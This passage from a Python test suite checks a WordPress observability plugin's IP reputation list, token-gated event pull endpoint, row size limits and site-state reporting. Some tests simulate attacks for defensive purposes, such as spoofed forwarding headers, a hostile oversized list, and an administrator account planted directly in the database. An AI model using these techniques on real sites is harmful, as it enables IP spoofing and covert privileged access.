    return php("set_ip_list_enabled( true ); echo update_ip_list( true );")


def ip_file():
    return shell(f"ls {UPLOADS}/reputation-*.bin")


class IpList(unittest.TestCase):
    def setUp(self):
        self.assertEqual(set_ip_list(), "ok")

    @classmethod
    def tearDownClass(cls):
        php("set_ip_list_enabled( false );")

    def reputation(self, ip, **headers):
        return recorded("/hello-world/", headers={"X-Test-Ip": ip, **headers})[1].get("ip_reputation")

    def update(self, prepare="true"):
        """Prepares, forces an update, and returns (result, requests made)."""
        shell(f"rm -f wp-content/test-lists/log; {prepare}")
        result = php("echo update_ip_list( true );")
        return result, [json.loads(line) for line in shell("cat wp-content/test-lists/log").splitlines()]

    def test_levels(self):
        for ip, expected in [("45.10.0.1", "malicious"), ("45.10.0.2", "malicious"), ("45.10.0.3", "suspicious"),
                             ("45.10.0.4", "suspicious"), ("45.10.0.5", None), ("::ffff:45.10.0.1", "malicious"), ("2a0e:1234::1", None),
                             ("46.0.0.9", "suspicious"), ("46.46.223.9", "suspicious"), ("46.46.224.9", None),
                             ("10.1.2.3", None), ("0.0.0.0", None), ("255.255.255.255", None), ("anything", None)]:
            with self.subTest(ip):
                self.assertEqual(self.reputation(ip), expected)

    def test_file_name_cannot_be_guessed(self):
        # .htaccess files do nothing on nginx: the name itself has to protect the file.
        names = {pathlib.Path(ip_file()).name}
        for _ in range(2):
            php("set_ip_list_enabled( false );")
            self.assertEqual(shell(f"ls {UPLOADS} | grep -c reputation || true"), "0")
            set_ip_list()
            names.add(pathlib.Path(ip_file()).name)
        self.assertEqual(len(names), 3)
        for name in names:
            self.assertRegex(name, r"^reputation-[0-9a-f]{32}\.bin$")
        self.assertNotIn("reputation", visit(f"/{UPLOADS}/")[2])

    def test_turning_off_deletes_every_file(self):
        other = f"{UPLOADS}/reputation-{'ab' * 16}.bin"
        shell(f"touch {other} {other}.tmp {other}.download")
        php("set_ip_list_enabled( false );")
        self.assertEqual(shell(f"ls {UPLOADS} | grep -c reputation || true"), "0")

    def test_turned_off_during_the_download(self):
        # Another request unticks the box: the running task still has the old options in memory.
        for off in ("DELETE FROM $wpdb->options WHERE option_name = 'centobs_ip_list_file'",
                    "UPDATE $wpdb->options SET option_value = REPEAT( 'cd', 16 ) WHERE option_name = 'centobs_ip_list_file'"):
            with self.subTest(off.split()[0]):
                set_ip_list()
                shell(f"rm {UPLOADS}/reputation-*; rm -f wp-content/test-lists/log")
                result = php("""
                    add_filter( 'pre_http_request', function ( $answer ) { global $wpdb; $wpdb->query( "%s" ); return $answer; }, 99 );
                    wp_clear_scheduled_hook( 'centobs_update_ip_list' );
                    echo update_ip_list( true ), ' ', wp_next_scheduled( 'centobs_update_ip_list' ) ? 'scheduled' : 'not scheduled';""" % off)
                self.assertEqual(result, "disabled not scheduled")
                self.assertEqual(shell(f"ls {UPLOADS} | grep -c reputation || true"), "0")

    def test_uploads_on_remote_storage(self):
        # Every page would have to read the file over the network: the list and the pause are given up instead.
        self.assertEqual(json.loads(php("""
            add_filter( 'upload_dir', fn( $d ) => array_merge( $d, array( 'basedir' => 'php://memory' ) ) );
            start_pause();
            Request_State::$paused = null;
            echo wp_json_encode( array( data_dir(), update_ip_list( true ), ip_reputation( '45.10.0.1' ), is_paused() ) );""")),
            ["", "folder_not_writable", None, False])

    def test_only_the_address_of_the_connection_counts(self):
        forged = {"X-Forwarded-For": "45.10.0.1", "X-Real-Ip": "45.10.0.1", "Client-Ip": "45.10.0.1", "Forwarded": "for=45.10.0.1"}
        self.assertIsNone(self.reputation("45.10.0.5", **forged))

    def test_address_never_stored(self):
        self.reputation("45.10.0.1")
        visit("/wp-login.php", {"log": "jane.doe", "pwd": "x"}, {"X-Test-Ip": "45.10.0.1"})
        content = sql(f"SELECT data FROM {TABLE}") + sql(OUR_OPTIONS)
        self.assertNotIn("45.10.0", content)
        self.assertNotIn("jane", content)

    def test_failed_login(self):
        before = last_id()
        visit("/wp-login.php", {"log": "jane.doe", "pwd": "x"}, {"X-Test-Ip": "45.10.0.3"})
        found = {e.pop("event_name"): e for e in events(before)}
        self.assertEqual(set(found), {"request", "login_failed"})
        self.assertRegex(found["login_failed"].pop("@timestamp"), r"Z$")
        self.assertEqual(found["login_failed"], {"schema_version": 1, "route": "login", "attempts": 1, "ip_reputation": "suspicious"})

    def test_conditional_request(self):
        shell(f"touch -d @{int(time.time()) - 3 * DAY} {ip_file()}")
        result, requests = self.update()
        self.assertEqual((result, [r[1] for r in requests]), ("ok", [304]))
        self.assertGreater(int(shell(f"stat -c %Y {ip_file()}")), time.time() - 60)
        self.assertEqual(self.reputation("45.10.0.1"), "malicious")
        result, requests = self.update("sed -i 's/^45.10.0.1\t.*/45.10.0.9\t9/' wp-content/test-lists/ipsum.txt")
        self.assertEqual((result, [r[1] for r in requests]), ("ok", [200]))
        self.assertEqual([self.reputation(ip) for ip in ("45.10.0.1", "45.10.0.9")], [None, "malicious"])
        # Without a usable file, the whole list is asked for again.
        self.assertEqual([r[1] for r in self.update(f"echo x > {ip_file()}")[1]], [200])

    def test_what_is_sent_and_accepted(self):
        for name, _, redirects, limit, agent in self.update()[1]:
            self.assertEqual((name, redirects, agent), ("ipsum.txt", 0, SLUG))
            self.assertLessEqual(limit, 8 * 2**20)
        result = self.update(f"rm {ip_file()}; touch wp-content/test-lists/redirect")[0]
        shell("rm wp-content/test-lists/redirect")
        self.assertEqual(result, "download_failed")
        self.assertEqual(set_ip_list("\n" * (8 * 2**20)), "too_large")

    def test_memory_for_a_hostile_list(self):
        shell("yes '1.1.1.1\t1' | head -c 7000000 > wp-content/test-lists/ipsum.txt")
        peak = php("ini_set( 'memory_limit', '128M' ); $a = memory_get_usage(); update_ip_list( true ); echo ( memory_get_peak_usage() - $a ) / 1048576;")
        self.assertLess(float(peak), 40)

    def test_wrong_lists_refused(self):
        before = shell(f"sha256sum {ip_file()}")
        half = "".join(f"46.0.{i >> 8}.{i & 255}\t{'x' if i % 2 else 1}\n" for i in range(24000))
        for name, (options, expected) in {
            "html": ({"ipsum": "<html>broken</html>"}, "unexpected_content"), "empty": ({"ipsum": ""}, "too_short"),
            "short": ({"filler": 100}, "too_short"), "half wrong": ({"ipsum": half}, "unexpected_content"),
        }.items():
            with self.subTest(name):
                self.assertEqual(set_ip_list(**options), expected)
                self.assertEqual(shell(f"sha256sum {ip_file()}"), before)
        self.assertEqual(shell(f"ls -A {UPLOADS}").split("\n"), [".htaccess", "index.html", pathlib.Path(ip_file()).name])
        self.assertEqual(self.reputation("45.10.0.1"), "malicious")

    def test_delay_after_failures(self):
        read = lambda: json.loads(wp("option", "get", "centobs_ip_list", "--format=json"))
        shell("rm wp-content/test-lists/ipsum.txt")
        for n, hours in enumerate((1, 3, 9, 23), 1):
            php("update_ip_list( true );")
            self.assertEqual(read()["failures"], n)
            self.assertLessEqual(int(php("echo wp_next_scheduled( 'centobs_update_ip_list' ) - time();")), hours * 3600 + 5)
            self.assertEqual(php(f"echo ip_list_delay( {n} );"), str(hours * 3600))
            self.assertEqual(php("echo update_ip_list();"), "too_early")
        # When its time comes, the new try happens, without waiting for the next day.
        php("$o = get_option( 'centobs_ip_list' ); $o['failures'] = 1; $o['tried'] -= 3601; update_option( 'centobs_ip_list', $o );")
        self.assertEqual(php("echo update_ip_list();"), "download_failed")
        self.assertIn("refused (download failed)", Browser().log_in("test-admin")(SETTINGS)[2])
        self.assertEqual(set_ip_list(), "ok")
        self.assertEqual(read()["failures"], 0)

    def test_clock_set_back(self):
        php(f"$o = get_option( 'centobs_ip_list' ); $o['tried'] = time() + {365 * DAY}; update_option( 'centobs_ip_list', $o );")
        self.assertEqual(php("echo update_ip_list();"), "ok")
        shell(f"touch -d @{int(time.time()) + 30 * DAY} {ip_file()}")
        self.assertIsNone(self.reputation("45.10.0.1"))

    def test_off_by_default(self):
        php("set_ip_list_enabled( false );")
        self.assertNotIn("centobs_update_ip_list", scheduled())
        self.assertEqual(shell(f"ls {UPLOADS} | grep -c reputation || true"), "0")
        self.assertIsNone(self.reputation("45.10.0.1"))
        self.assertEqual(php("echo update_ip_list( true );"), "disabled")
        wp("option", "delete", "centobs_ip_list_enabled")
        self.assertEqual(php("echo update_ip_list( true );"), "disabled")

    def test_random_hour(self):
        delays = json.loads(php("""
            $d = array();
            for ( $i = 0; $i < 8; $i++ ) {
                set_ip_list_enabled( false ); set_ip_list_enabled( true );
                foreach ( _get_cron_array() as $time => $hooks ) {
                    foreach ( $hooks['centobs_update_ip_list'] ?? array() as $e ) { if ( $e['schedule'] ) { $d[] = $time - time(); } }
                }
            }
            echo wp_json_encode( $d );"""))
        self.assertEqual(len(delays), 8)
        self.assertGreater(len({d // 60 for d in delays}), 3)
        self.assertTrue(all(3000 < d <= DAY for d in delays))

    def test_one_download_a_day(self):
        count = lambda: int(shell("cat wp-content/test-lists/log 2>/dev/null | wc -l"))
        self.assertIn("centobs_update_ip_list", scheduled())
        n = count()
        wp("cron", "event", "run", "centobs_update_ip_list")
        self.assertEqual(count(), n)
        php("$o = get_option( 'centobs_ip_list' ); $o['tried'] -= DAY_IN_SECONDS; update_option( 'centobs_ip_list', $o );")
        wp("cron", "event", "run", "centobs_update_ip_list")
        self.assertEqual(count(), n + 1)

    def test_uploads_folder_moved(self):
        wp("option", "update", "upload_path", "wp-content/moved")
        try:
            self.assertEqual(set_ip_list(), "ok")
            shell(f"ls wp-content/moved/{SLUG}/reputation-*.bin")
            self.assertEqual(self.reputation("45.10.0.1"), "malicious")
        finally:
            wp("option", "update", "upload_path", "")
            shell("rm -rf wp-content/moved")

    def test_database_hangs_up_during_the_download(self):
        # A download can outlast the patience of MySQL: the result must be saved all the same.
        php("""
            add_filter( 'pre_http_request', function ( $r ) { $GLOBALS['wpdb']->query( 'SET SESSION wait_timeout = 1' ); sleep( 2 ); return $r; }, 99 );
            delete_option( 'centobs_ip_list' );
            update_ip_list( true );""")
        self.assertEqual(json.loads(wp("option", "get", "centobs_ip_list", "--format=json")).get("result"), "ok")

    def test_file_damaged_expired_or_missing(self):
        for name, command in {"cut": "head -c 5000 FILE > x && cat x > FILE && rm x", "anything": "echo zzzz > FILE",
                              "empty": ": > FILE", "missing": "rm FILE"}.items():
            with self.subTest(name):
                set_ip_list()
                shell(command.replace("FILE", ip_file()))
                self.assertIsNone(self.reputation("45.10.0.1"))
        set_ip_list()
        shell(f"touch -d @{int(time.time()) - 8 * DAY} {ip_file()}")
        self.assertIsNone(self.reputation("45.10.0.1"))

    def test_fast_search(self):
        ms = float(php("""
            $t = array();
            for ( $i = 0; $i < 500; $i++ ) { $d = hrtime( true ); ip_reputation( "46.10.$i.9" ); $t[] = hrtime( true ) - $d; }
            sort( $t ); echo $t[250] / 1e6;"""))
        self.assertLess(ms, 0.5)

    def test_source_shown(self):
        self.assertIn("https://github.com/stamparm/ipsum", Browser().log_in("test-admin")(SETTINGS)[2])


class RealDownload(unittest.TestCase):
    """The other list tests replace the HTTP layer. This one goes through the real one, against a local server."""

    ROUTER = """<?php
$path = parse_url( $_SERVER['REQUEST_URI'], PHP_URL_PATH );
if ( str_contains( $_SERVER['HTTP_ACCEPT_ENCODING'] ?? '', 'gzip' ) ) { header( 'Content-Encoding: gzip' ); echo gzencode( 'compressed' ); return; }
if ( '/moved' === $path ) { header( 'Location: /list', true, 302 ); return; }
header( 'ETag: "v1"' );
if ( '"v1"' === ( $_SERVER['HTTP_IF_NONE_MATCH'] ?? '' ) ) { http_response_code( 304 ); return; }
echo str_repeat( 'x', '/big' === $path ? 3000000 : 1000 );
"""

    def download(self, path, etag="", size=100000, without_curl=False):
        code = f"""namespace CentralObservabilityConnector;
            add_filter( 'http_request_host_is_external', '__return_true' );
            $file = get_temp_dir() . 'list.tmp';
            try {{
                $r = download_list( 'http://127.0.0.1:8080{path}', {size}, $file, '{etag}' );
                echo null === $r ? 'unchanged' : $r . ' ' . filesize( $file );
            }} catch ( \\DomainException $e ) {{ echo $e->getMessage(), ' ', is_file( $file ) ? filesize( $file ) : 0; }}
            @unlink( $file );"""
        php_options = ["-d", "disable_functions=curl_init,curl_exec"] if without_curl else []
        return compose("exec", "-T", "cli", "php", *php_options, "/usr/local/bin/wp", "eval", code)

    def test_etag_redirect_and_size_limit(self):
        shell("cat > /tmp/router.php", stdin=self.ROUTER)
        compose("exec", "-d", "cli", "php", "-S", "127.0.0.1:8080", "/tmp/router.php")
        self.addCleanup(shell, "pkill -f router.php", check=False)
        time.sleep(1)
        for without_curl in (False, True):  # Without curl, WordPress would save a compressed answer as it is.
            with self.subTest(without_curl=without_curl):
                self.assertEqual(self.download("/list", without_curl=without_curl), '"v1" 1000')
                self.assertEqual(self.download("/list", etag='"v1"', without_curl=without_curl), "unchanged")
                self.assertIn("download_failed", self.download("/moved", without_curl=without_curl))
                message, size = self.download("/big", without_curl=without_curl).rsplit(" ", 1)
                self.assertEqual(message, "too_large")
                self.assertLessEqual(int(size), 100001)


class Pull(unittest.TestCase):
    def setUp(self):
        self.token = set_token()

    def test_same_404_as_a_missing_route(self):
        other = visit(f"/wp-json/{SLUG}/v1/other")
        for headers in ({}, {"X-Centobs-Token": "wrong"}, {"Authorization": "Bearer wrong"}, {"Authorization": "Basic YTpi"}):
            code, _, body = visit(PULL, headers=headers)
            self.assertEqual((code, body), (404, other[2]))
        self.assertNotIn(SLUG, visit("/wp-json/")[2])
        # Headers included: nothing gives the route away.
        clean = lambda r: (r[0], sorted((n, v) for n, v in r[1].items() if n != "Date"), r[2])
        wrong = "centobs_" + "f" * 43
        before, saved = last_id(), sql(OUR_OPTIONS)
        self.assertEqual(clean(pull(wrong)), clean(visit(f"/wp-json/{SLUG}/v1/other", headers={"X-Centobs-Token": wrong})))
        self.assertEqual([e["route"] for e in events(before)], ["rest:unknown"] * 2)
        self.assertEqual(sql(OUR_OPTIONS), saved)  # A stranger causes no write to the options.

    def test_closed_without_a_fingerprint(self):
        wp("option", "delete", "centobs_fingerprint")
        for token in (self.token, "", hashlib.sha256(b"").hexdigest()):
            self.assertEqual(pull(token)[0], 404)

    def test_exact_form_of_the_token(self):
        for token in ("x" * 43, "centobs_short", "centobs_" + "a" * 44, "other_" + "a" * 43, "centobs_" + "a" * 42 + "!"):
            wp("option", "update", "centobs_fingerprint", hashlib.sha256(token.encode()).hexdigest())
            for header in ("X-Centobs-Token", "Authorization"):
                self.assertEqual(pull(token, header=header)[0], 404)

    def test_read_only(self):
        for method in ("POST", "PUT", "DELETE"):
            self.assertEqual(visit(PULL, b"", {"X-Centobs-Token": self.token}, method)[0], 404)

    def test_ndjson_and_cursor(self):
        for _ in range(3):
            visit("/hello-world/")
        time.sleep(6)
        for header in ("X-Centobs-Token", "Authorization"):
            code, h, body = pull(self.token, limit=2, header=header)
            self.assertEqual(code, 200)
        self.assertIn("application/x-ndjson", h["Content-Type"])
        lines = [json.loads(line) for line in body.splitlines()]
        self.assertEqual((len(lines), h["X-Centobs-Count"], h["X-Centobs-More"]), (2, "2", "1"))
        self.assertEqual(lines[-1]["event_id"], f"{h['X-Centobs-Stream']}-{h['X-Centobs-Cursor']}")
        _, h2, body2 = pull(self.token, after=h["X-Centobs-Cursor"], stream=h["X-Centobs-Stream"])
        rest = [json.loads(line)["event_id"] for line in body2.splitlines()]
        self.assertTrue(rest and lines[-1]["event_id"] not in rest)
        self.assertEqual(h2["X-Centobs-More"], "0")

    def test_very_recent_events_wait(self):
        # A row with a lower number may still be on its way: reading does not go past it.
        visit("/hello-world/")
        end = last_id()
        self.assertLess(int(pull(self.token)[1]["X-Centobs-Cursor"]), end)
        time.sleep(6)
        self.assertGreaterEqual(int(pull(self.token)[1]["X-Centobs-Cursor"]), end)

    def test_other_stream_or_cursor_ahead_starts_again(self):
        time.sleep(6)
        h = pull(self.token, limit=1)[1]
        other = pull(self.token, after=h["X-Centobs-Cursor"], limit=1, stream="0123456789abcdef")[1]
        self.assertEqual(other["X-Centobs-Cursor"], h["X-Centobs-Cursor"])
        _, h2, body = pull(self.token, after=10**12, stream=h["X-Centobs-Stream"])
        self.assertNotEqual(h2["X-Centobs-Stream"], h["X-Centobs-Stream"])
        self.assertTrue(body)

    def test_backup_restored_then_overtaken(self):
        # Same number, other row: the database went back in time, then caught up.
        visit("/")
        visit("/")
        time.sleep(6)
        h = pull(self.token, limit=2)[1]
        n, stream, checkpoint = h["X-Centobs-Cursor"], h["X-Centobs-Stream"], int(h["X-Centobs-Checkpoint"])
        self.assertEqual(pull(self.token, n, 1, stream, checkpoint=checkpoint)[1]["X-Centobs-Stream"], stream)
        other = pull(self.token, n, 1, stream, checkpoint=checkpoint - 1)[1]
        self.assertNotEqual(other["X-Centobs-Stream"], stream)
        self.assertLess(int(other["X-Centobs-Cursor"]), int(n))

    def test_https_required(self):
        wp("config", "delete", "CENTOBS_ALLOW_HTTP")
        time.sleep(3)
        try:
            self.assertEqual(pull(self.token)[0], 404)
            # The wp-config.php of the Docker image trusts this header: WordPress then knows it is in HTTPS.
            self.assertEqual(visit(PULL, headers={"X-Centobs-Token": self.token, "X-Forwarded-Proto": "https"})[0], 200)
            self.assertIn("HTTPS behind a proxy", Browser().log_in("test-admin")(SETTINGS)[2])
        finally:
            wp("config", "set", "CENTOBS_ALLOW_HTTP", "true", "--raw")
            time.sleep(3)

    def test_never_cached(self):
        for more, code in (("", 200), ("?_envelope=1", 200), ("?limit=0", 400), ("?_jsonp=f", 200)):
            with self.subTest(more):
                c, h, _ = visit(PULL + more, headers={"X-Centobs-Token": self.token})
                self.assertEqual(c, code)
                self.assertIn("no-store", h["Cache-Control"])
                self.assertIn("X-Centobs-Token", ", ".join(h.get_all("Vary") or []))
        self.assertNotIn("X-Centobs-Token", ", ".join(visit(PULL)[1].get_all("Vary") or []))

    def test_with_clumsy_neighbours(self):
        visit("/")
        visit("/")
        time.sleep(6)
        for option in ("test_early_rest", "test_blank_line"):
            with self.subTest(option):
                wp("option", "update", option, "1")
                try:
                    code, _, body = pull(self.token, limit=2)
                    self.assertEqual((code, len(body.split("\n")) - 1, body[:13]), (200, 2, '{"event_id":"'))
                    self.assertEqual(pull("centobs_" + "a" * 43)[0], 404)
                finally:
                    wp("option", "delete", option)

    def test_plain_permalinks(self):
        wp("option", "update", "permalink_structure", "")
        try:
            self.assertEqual(visit(f"/?rest_route=/{SLUG}/v1/events&after=0", headers={"X-Centobs-Token": self.token})[0], 200)
        finally:
            wp("option", "update", "permalink_structure", "/%postname%/")

    def test_a_successful_pull_is_not_an_event(self):
        pull(self.token)
        before = last_id()
        pull(self.token)
        self.assertEqual(events(before), [])


class Sizes(unittest.TestCase):
    """Collectors refuse a line above 4,096 bytes, and a page above 64 KB + 1 KB per line asked: too large, it would block every later pull."""
    MESSAGES = ("fatal_message", "warning_message", "mail_message")  # In the order in which they are kept.

    def store(self, **fields):
        """Stores one event through the plugin; returns (size of the row, event read back)."""
        before = last_id()
        event = json.dumps({"event_name": "request", "route": "front", **fields})
        php(f"$event = json_decode( <<<'E'\n{event}\nE, true ); with_short_waits( fn() => insert_events( array( $event ), now_ms() ) );")
        found = events(before)
        self.assertEqual(len(found), 1)
        return int(sql(f"SELECT LENGTH(data) FROM {TABLE} WHERE id > {before}")), found[0]

    def test_ordinary_row_unchanged(self):
        fields = {"fatal_stack": ["index.php(17)"], "fatal_message": "No cart"}
        self.assertEqual(self.store(**fields)[1], {"event_name": "request", "route": "front", **fields})

    def test_stack_shortened_first(self):
        stack = [f"plugins/{'a' * 190}/{n}.php(12)" for n in range(10)]
        size, e = self.store(fatal_stack=stack, fatal_message="é" * 300)  # Each "é" takes 6 bytes.
        self.assertLessEqual(size, 3500)
        self.assertGreater(size, 3200)  # No more is removed than needed.
        self.assertEqual(e["fatal_message"], "é" * 300)
        self.assertEqual(e["fatal_stack"], stack[:len(e["fatal_stack"])])  # The innermost frames stay.

    def test_messages_removed_next(self):
        stack = [f"plugins/a/{n}.php(12)" for n in range(10)]
        for text in ("é" * 300, "\U0001f600" * 300):  # 1,800 and 3,600 bytes.
            size, e = self.store(fatal_stack=stack, **dict.fromkeys(self.MESSAGES, text))
            self.assertLessEqual(size, 3500)
            self.assertEqual((e["event_name"], e["route"], e["fatal_stack"]), ("request", "front", stack[:1]))
            # The message of the fatal error is the last one to go.
            self.assertEqual([n for n in self.MESSAGES if n in e], ["fatal_message"] if text[0] == "é" else [])

    def fill(self, count):
        """Empties the table and adds rows of 3,400 bytes, as a site full of errors would hold. Returns their numbers."""
        php("with_short_waits( fn() => empty_buffer() );")
        moment = time.time() - 60
        e = {"schema_version": 1, "@timestamp": time.strftime("%Y-%m-%dT%H:%M:%S.000Z", time.gmtime(moment)), "event_name": "request", "method": "GET",
             "route": "front", "status": 500, "duration_ms": 1.5, "db_queries": 1, "memory_peak_mb": 2, "fatal": True, "fatal_message": ""}
        e["fatal_message"] = "x" * (3400 - len(json.dumps(e)))
        before = last_id()
        add_rows(count, int(moment * 1000), json.dumps(e))
        return [int(n) for n in sql(f"SELECT id FROM {TABLE} WHERE id > {before} AND LENGTH(data) = 3400 ORDER BY id").splitlines()]

    def test_large_rows_pulled_by_the_first_collector(self):
        token, numbers = set_token(), self.fill(1000)
        self.assertEqual(len(numbers), 1000)
        with tempfile.TemporaryDirectory() as d:
            d = pathlib.Path(d)
            old = subprocess.run(["git", "show", "v0.1.0:collector/collector.py"], cwd=HERE.parent, check=True, capture_output=True).stdout
            (d / "collector.py").write_bytes(old)
            (d / "token").write_text(token + "\n")
            (d / "token").chmod(0o600)
            r = subprocess.run([sys.executable, str(d / "collector.py"), "--url", URL, "--site", "example.com", "--allow-http", "--token", str(d / "token"),
                                "--state", str(d / "state.json"), "--output", str(d / "out.ndjson"), "--once"], capture_output=True, text=True)
            self.assertEqual(r.returncode, 0, r.stderr)
            self.assertNotIn("discarded", r.stderr)
            lines = [json.loads(line) for line in (d / "out.ndjson").read_text().splitlines()]
        self.assertEqual([int(e["event_id"].split("-")[1]) for e in lines if e["event_name"] == "request" and e["status"] == 500], numbers)

    def test_page_limited_in_bytes(self):
        token, numbers = set_token(), self.fill(40)
        after, seen = 0, []
        for limit in (1, 1, 10, 20, 5000):
            _, h, body = pull(token, after, limit)
            lines = body.splitlines()
            self.assertEqual(int(h["X-Centobs-Count"]), len(lines))
            self.assertTrue(len(lines) == 1 or len(body) <= 1024 * limit)  # One line at least, or the pull would never move forward.
            self.assertEqual(h["X-Centobs-More"], "0" if limit == 5000 else "1")
            after = h["X-Centobs-Cursor"]
            seen += [json.loads(line) for line in lines]
        self.assertEqual([int(e["event_id"].split("-")[1]) for e in seen if e["event_name"] == "request"], numbers)

    def test_page_limited_in_rows(self):
        # WordPress leaves 40 MB to a page by default: 5,000 of these rows would not fit, nor would they at any later pull.
        token = set_token()
        self.fill(5000)
        code, h, body = visit(f"{PULL}?limit=5000", headers={"X-Centobs-Token": token, "X-Test-Memory": "40M"})
        self.assertEqual((code, h["X-Centobs-More"]), (200, "1"))
        self.assertLessEqual(len(body), 1024 * 1000)
        php("with_short_waits( fn() => empty_buffer() );")
        add_rows(1500, int(time.time() * 1000) - 60000, '{"event_name":"request"}')
        _, h, _ = pull(token, limit=5000)
        self.assertEqual((h["X-Centobs-Count"], h["X-Centobs-More"]), ("1000", "1"))
        _, h, _ = pull(token, h["X-Centobs-Cursor"], 5000)
        self.assertGreaterEqual(int(h["X-Centobs-Count"]), 500)
        self.assertEqual(h["X-Centobs-More"], "0")

    @classmethod
    def tearDownClass(cls):
        php("with_short_waits( fn() => empty_buffer() );")


class SiteState(unittest.TestCase):
    def setUp(self):
        self.token = set_token()

    def tearDown(self):
        wp("config", "delete", "CENTOBS_MAX_ROWS", check=False)

    def force(self, after=0, stream=""):
        """Makes a state due, pulls, and returns it."""
        wp("option", "update", "centobs_last_state", str(int(time.time()) - 7200))
        before = last_id()
        pull(self.token, after=after, stream=stream, limit=1)
        return next(e for e in events(before) if e["event_name"] == "site_state")

    def test_content(self):
        pull(self.token)
        sql(f"UPDATE {TABLE} SET failed_logins = 0")
        for _ in range(3):
            visit("/wp-login.php", {"log": "jane.doe", "pwd": "x"})
        time.sleep(1.1)  # The current second belongs to the next state.
        e = self.force()
        self.assertEqual(set(e) - {"ip_list_age_h"}, {
            "schema_version", "@timestamp", "event_name", "wp_version", "php_version", "theme", "theme_version", "plugins_active", "plugins_installed",
            "updates_core", "updates_plugins", "updates_themes", "failed_logins", "period_s", "cron_late", "page_cache", "buffer_rows", "buffer_dropped",
            "administrators", "plugin_version"})
        self.assertIn(f"const VERSION          = '{e['plugin_version']}';", (HERE.parent / f"{SLUG}.php").read_text())
        self.assertEqual(e["failed_logins"], 3)
        self.assertGreaterEqual(e["plugins_active"], 2)
        self.assertTrue(7100 < e["period_s"] < 7400)
        self.assertRegex(e["wp_version"], r"^\d+\.\d+")
        before = last_id()
        pull(self.token)
        self.assertEqual(events(before), [])  # One an hour.

    def test_administrators_added_in_the_database(self):
        # No hook sees them, and a filter can hide them from the list of accounts.
        count = self.force()["administrators"]
        self.assertGreaterEqual(count, 1)
        roles = 'a:1:{s:13:"administrator";b:1;}'
        add = f"INSERT INTO wp_usermeta (user_id, meta_key, meta_value) SELECT ID, 'wp_capabilities', '{roles}' FROM wp_users WHERE user_login = 'hidden-admin'"
        joined = "wp_usermeta m JOIN wp_users u ON u.ID = m.user_id"
        sql("INSERT INTO wp_users (user_login) VALUES ('hidden-admin')")
        try:
            sql(add)
            self.assertEqual(self.force()["administrators"], count + 1)
            sql(add)  # Same account.
            self.assertEqual(self.force()["administrators"], count + 1)
            roles = 'a:1:{s:18:"shop-administrator";b:1;}'
            sql(f"UPDATE {joined} SET m.meta_value = '{roles}' WHERE u.user_login = 'hidden-admin'")
            self.assertEqual(self.force()["administrators"], count)
        finally:
            sql(f"DELETE m FROM {joined} WHERE u.user_login = 'hidden-admin'; DELETE FROM wp_users WHERE user_login = 'hidden-admin'")

    def test_administrators_among_100000_accounts(self):
        row = "(4000000000, 'wp_capabilities', 'a:1:{s:10:\"subscriber\";b:1;}')"
        sql("INSERT INTO wp_usermeta (user_id, meta_key, meta_value) VALUES " + ",".join([row] * 1000))
        try:
            for _ in range(7):
                sql("INSERT INTO wp_usermeta (user_id, meta_key, meta_value) SELECT user_id, meta_key, meta_value FROM wp_usermeta WHERE user_id = 4000000000")
            count, ms = php("$t = hrtime( true ); echo count_administrators(), ' ', ( hrtime( true ) - $t ) / 1e6;").split()
            print(f"administrators counted among 128,000 accounts in {float(ms):.0f} ms", file=sys.stderr)
            self.assertGreaterEqual(int(count), 1)
            self.assertLess(float(ms), 200)  # Slower, it would have to be counted once a day.
        finally:
            sql("DELETE FROM wp_usermeta WHERE user_id = 4000000000")

    def test_period_kept_if_the_write_fails(self):
        before = int(time.time()) - 7200
        wp("option", "update", "centobs_last_state", str(before))
        self.assertEqual(php("""
            with_short_waits( function () {
                add_filter( 'pre_option_active_plugins', function () { throw new \\RuntimeException( 'x' ); } );
                echo record_site_state_if_due( 0 ) ? 'yes' : 'no';
            } );"""), "no")
        self.assertEqual(wp("option", "get", "centobs_last_state"), str(before))

    def test_clock_set_back(self):
        wp("option", "update", "centobs_last_state", str(int(time.time()) + 365 * DAY))
        before = last_id()
        pull(self.token)
        self.assertEqual([e["period_s"] for e in events(before)], [0])

    def test_lost_events_reported(self):
        visit("/")
        self.force()
        time.sleep(6)
        h = pull(self.token)[1]  # Everything is read; what follows is not.
        read, stream = int(h["X-Centobs-Cursor"]), h["X-Centobs-Stream"]
        self.assertEqual(self.force(read, stream)["buffer_dropped"], 0)
        set_max_rows("50")
        add_rows(500)
        expected = last_id() - 50 - read
        self.assertGreater(expected, 400)
        self.assertEqual(self.force(read, stream)["buffer_dropped"], expected)
        # Counted once, even if the collector asks again or lost its cursor.
        self.assertLessEqual(self.force(read, stream)["buffer_dropped"], 3)
        self.assertLessEqual(self.force()["buffer_dropped"], 3)

    def test_losses_counted_after_a_new_table(self):
        # The table is gone but not the options: the old number, which is higher, must not hide the losses.
        add_rows(1000, ts_ms=1000)
        pull(self.token)
        self.assertGreater(last_id(), 1000)
        wp("plugin", "deactivate", SLUG)
        sql(f"DROP TABLE {TABLE}")
        wp("plugin", "activate", SLUG)
        set_max_rows("50")
        add_rows(300)
        expected = last_id() - 50
        self.assertEqual(self.force(90000, "0123456789abcdef")["buffer_dropped"], expected)

    def test_no_false_loss_when_numbering_goes_on(self):
        add_rows(300)
        time.sleep(6)
        read = pull(self.token)[1]["X-Centobs-Cursor"]
        with self.subTest("host that forbids TRUNCATE"):
            php("""add_filter( 'query', fn( $q ) => str_starts_with( $q, 'TRUNCATE' ) ? 'TRUNCATE TABLE forbidden' : $q );
                with_short_waits( __NAMESPACE__ . '\\\\empty_buffer' );""")
            self.assertEqual(count_rows(), 0)
            visit("/")
            self.assertGreater(last_id(), int(read))
            self.assertLessEqual(self.force()["buffer_dropped"], 1)
        with self.subTest("rows deleted while the plugin was stopped"):
            time.sleep(6)
            h = pull(self.token)[1]
            read, stream = h["X-Centobs-Cursor"], h["X-Centobs-Stream"]
            sql(f"DELETE FROM {TABLE}")
            self.assertEqual(pull(self.token, read, stream=stream, checkpoint=h["X-Centobs-Checkpoint"])[1]["X-Centobs-Stream"], stream)
            visit("/")
            self.assertEqual(self.force(read, stream)["buffer_dropped"], 0)

    def test_no_false_loss_after_a_new_installation_on_the_old_table(self):
        shell("mkdir -p wp-content/mu-plugins && cat > wp-content/mu-plugins/no-drop.php", stdin=NO_DROP)
        try:
            for rows_left in (0, 5):
                with self.subTest(rows_left=rows_left):
                    add_rows(300)
                    wp("plugin", "deactivate", SLUG)
                    wp("plugin", "uninstall", SLUG)
                    if rows_left:
                        add_rows(rows_left)
                    wp("plugin", "install", f"/dist/{SLUG}.zip", "--activate")
                    self.token = set_token()
                    time.sleep(3)
